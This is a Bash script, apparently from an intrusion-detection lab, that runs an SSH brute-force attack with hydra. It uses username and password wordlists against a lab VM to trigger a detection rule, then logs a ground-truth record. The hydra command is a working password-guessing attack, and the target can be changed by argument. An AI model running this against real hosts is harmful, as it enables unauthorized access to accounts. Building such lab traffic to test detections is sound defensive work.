#!/usr/bin/env bash
# Attack script: Basic - SSH Brute Force. Tool that: hydra.
# Trigger: detections/basic-attack-rules/ssh-brute-force.spl
# Dich can co sshd bat dang nhap mat khau (VM3/VM4 deu cai openssh-server).
#
# Usage:
#   bash attacks/basic/run_ssh_bruteforce.sh [--target IP] [--src IP] \
#       [--users PATH] [--passwords PATH] [--tasks N] [--gt-file PATH]
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
REPO_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

TARGET="$VM3_IP"
SRC_LABEL="$VM1_IP"
USERS="$REPO_ROOT/attacks/wordlists/usernames.txt"
PASSWORDS="$REPO_ROOT/attacks/wordlists/passwords.txt"
TASKS=4
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --target) TARGET="${2:-$VM3_IP}"; shift 2 ;;
    --src) SRC_LABEL="${2:-$VM1_IP}"; shift 2 ;;
    --users) USERS="${2:-$USERS}"; shift 2 ;;
    --passwords) PASSWORDS="${2:-$PASSWORDS}"; shift 2 ;;
    --tasks) TASKS="${2:-4}"; shift 2 ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help) echo "Usage: $0 [--target IP] [--src IP] [--users PATH] [--passwords PATH] [--tasks N] [--gt-file PATH]"; exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

require_tool hydra "apt install hydra"
[[ -s "$USERS" ]] || die "Thieu wordlist user: $USERS"
[[ -s "$PASSWORDS" ]] || die "Thieu wordlist pass: $PASSWORDS"

n_users="$(grep -cve '^[[:space:]]*$' "$USERS")"
n_pass="$(grep -cve '^[[:space:]]*$' "$PASSWORDS")"
n_attempts="$(( n_users * n_pass ))"

EPISODE_ID="ep-basic-sshbrute-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
log "[Basic SSH Brute Force] episode=$EPISODE_ID src=$SRC_LABEL target=$TARGET:22 attempts=$n_attempts (hydra)"

# -I: khong doc restore; -t: so luong song song; -f: dung khi tim thay 1 cap dung
hydra -L "$USERS" -P "$PASSWORDS" -t "$TASKS" -f -I -o /dev/stdout "ssh://${TARGET}" || true

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"basic","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"ssh_brute_force_%s_attempts_hydra"}\n' \
  "$EPISODE_ID" "$START_TIME" "$END_TIME" "$SRC_LABEL" "$TARGET" "$n_attempts" >> "$GT_FILE"
log "[Basic SSH Brute Force] done; ground_truth appended to $GT_FILE"
